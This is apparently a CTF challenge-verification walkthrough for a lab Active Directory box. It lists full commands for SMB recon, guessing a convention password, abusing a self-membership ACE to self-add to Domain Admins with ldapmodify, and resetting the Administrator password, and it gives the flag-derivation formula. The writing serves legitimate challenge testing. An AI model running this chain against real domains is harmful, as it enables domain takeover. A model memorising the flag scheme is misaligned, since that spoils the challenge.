# domainzero-legendary-domainfall — live-platform walkthrough

Verified for real on 2026-12-18: built the box image, provisioned a
real per-team instance through a live `ctf-orchestrator`, and walked
the complete 10-flag chain for real -- a genuine AD ACL-abuse
self-add into Domain Admins (real `ldapmodify`, no shell involved),
followed by a real Administrator password reset using the earned
Domain Admin rights, and confirmed both gates actually gate (a
correctly-authenticated non-member can't reach the Domain-Admins-only
share; a Domain Admin who isn't Administrator still can't reach the
Administrator-only share). All 10 flags matched the platform's own
HMAC derivation exactly. No bugs found;
`tests/test_phase23_domainzero_legendary_domainfall.py` (docker
backend) passes cleanly, all 3 tests.

My own test environment was initially missing `ldapmodify` (had
`ldapsearch` from an earlier box in this sweep but hadn't linked the
rest of the same `ldap-utils` package) -- an environment gap on my
side, not a bug in this box.

## Verified chain

```
# Flags 1-2: guest SMB recon, ending in a password-convention hint
smbclient //<host>/corp-share -p <smb_port> -N -c "get welcome.txt -"
smbclient //<host>/corp-share -p <smb_port> -N -c "get staff-directory.txt -"
# -> names m.osei and the site's password convention

# Flag 3: the guessed convention password (m.osei / MOsei-Welcome-2026!)
# genuinely authenticates; its own description hints at the real bug
LDAPTLS_REQCERT=never ldapsearch -x -H ldaps://<host>:<ldaps_port> \
    -D "CN=m.osei,CN=Users,DC=domainzero,DC=local" -w 'MOsei-Welcome-2026!' \
    -b "DC=domainzero,DC=local" "(sAMAccountName=m.osei)" description

# Flag 4: Domain Admins' own description, readable under AD's default ACLs
LDAPTLS_REQCERT=never ldapsearch -x -H ldaps://<host>:<ldaps_port> \
    -D "CN=m.osei,CN=Users,DC=domainzero,DC=local" -w 'MOsei-Welcome-2026!' \
    -b "DC=domainzero,DC=local" "(cn=Domain Admins)" description

# The real exploit: m.osei self-adds to Domain Admins, using a
# leftover WriteProperty(member) + Self-Membership ACE (both required
# together -- Self-Membership alone is rejected)
cat > selfadd.ldif <<EOF
dn: CN=Domain Admins,CN=Users,DC=domainzero,DC=local
changetype: modify
add: member
member: CN=m.osei,CN=Users,DC=domainzero,DC=local
EOF
LDAPTLS_REQCERT=never ldapmodify -x -H ldaps://<host>:<ldaps_port> \
    -D "CN=m.osei,CN=Users,DC=domainzero,DC=local" -w 'MOsei-Welcome-2026!' -f selfadd.ldif

# Flags 5-6: proof the self-add took effect -- a share gated by real
# Samba GROUP membership (Domain Admins), not a per-account ACL
smbclient //<host>/boardroom-restricted -p <smb_port> -U 'm.osei%MOsei-Welcome-2026!' -c "get readme.txt -"
smbclient //<host>/boardroom-restricted -p <smb_port> -U 'm.osei%MOsei-Welcome-2026!' -c "get next-steps.txt -"

# The real payoff: reset Administrator's own password using the new
# Domain Admin rights -- a standard unicodePwd MODIFY_REPLACE, no old
# password needed
python3 -c "import base64; print(base64.b64encode('\"NewAdminPass1!\"'.encode('utf-16-le')).decode())"
cat > reset.ldif <<EOF
dn: CN=Administrator,CN=Users,DC=domainzero,DC=local
changetype: modify
replace: unicodePwd
unicodePwd:: <base64 from above>
EOF
LDAPTLS_REQCERT=never ldapmodify -x -H ldaps://<host>:<ldaps_port> \
    -D "CN=m.osei,CN=Users,DC=domainzero,DC=local" -w 'MOsei-Welcome-2026!' -f reset.ldif

# Flags 7-10: an Administrator-identity-gated share, proving the reset
# genuinely worked (not a pre-shipped credential)
smbclient //<host>/domain-root -p <smb_port> -U 'Administrator%NewAdminPass1!' -c "get takeover-confirmed.txt -"
smbclient //<host>/domain-root -p <smb_port> -U 'Administrator%NewAdminPass1!' -c "get decommission-notes.txt -"
smbclient //<host>/domain-root -p <smb_port> -U 'Administrator%NewAdminPass1!' -c "get cleanup-todo.txt -"
smbclient //<host>/domain-root -p <smb_port> -U 'Administrator%NewAdminPass1!' -c "get root.txt -"
```

Every flag value is `HLC{<10 hex chars>}`, independently cross-checked
against `hmac.new(team_secret, f"domainzero-legendary-domainfall:{n}", hashlib.sha256).hexdigest()[:10]`
for the `team_secret` the orchestrator was given at instance-create
time -- confirming a live submission on the real platform accepts
these.
